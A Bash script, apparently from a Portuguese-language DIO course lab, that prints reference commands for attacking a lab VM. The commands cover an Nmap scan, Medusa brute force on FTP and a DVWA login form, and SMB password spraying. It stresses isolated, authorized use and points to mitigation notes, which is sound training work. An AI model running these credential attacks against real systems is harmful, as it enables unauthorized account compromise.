#!/usr/bin/env bash
#
# exemplos_medusa.sh
# ------------------------------------------------------------------
# Comandos documentados dos 3 cenários do desafio DIO (Medusa).
#
# USO EXCLUSIVO EM LABORATÓRIO ISOLADO E AUTORIZADO.
# Edite a variável ALVO com o IP da SUA VM-alvo (host-only).
# Este script NÃO executa nada automaticamente: ele apenas imprime
# os comandos para você copiar, entender e rodar manualmente.
# ------------------------------------------------------------------

set -euo pipefail

ALVO="192.168.56.101"         # IP da VM alvo (ex.: Metasploitable 2)
USUARIOS="wordlists/usuarios.txt"
SENHAS="wordlists/senhas.txt"

cat <<EOF
=================================================================
 Laboratório Medusa — comandos de referência (NÃO executados)
 Alvo configurado: ${ALVO}
=================================================================

[0] Reconhecimento (Nmap)
    nmap -p 21,80,139,445 -sV ${ALVO}

[1] Força bruta FTP
    medusa -h ${ALVO} -U ${USUARIOS} -P ${SENHAS} -M ftp

[2] Formulário web (DVWA) — ajuste FORM/cookie conforme seu ambiente
    medusa -h ${ALVO} -U ${USUARIOS} -P ${SENHAS} -M http \\
           -m DIR:/dvwa/vulnerabilities/brute/ \\
           -m FORM:"username=^USER^&password=^PASS^&Login=Login" \\
           -m DENY-SIGNAL:"Username and/or password incorrect"

[3] Password spraying SMB (lista curta de senhas comuns, vários usuários)
    medusa -h ${ALVO} -U ${USUARIOS} -P ${SENHAS} -M smbnt -t 2

=================================================================
 Lembre-se: o objetivo é entender o ataque PARA saber defender.
 Veja as mitigações em ../configs e ../README.md
=================================================================
EOF
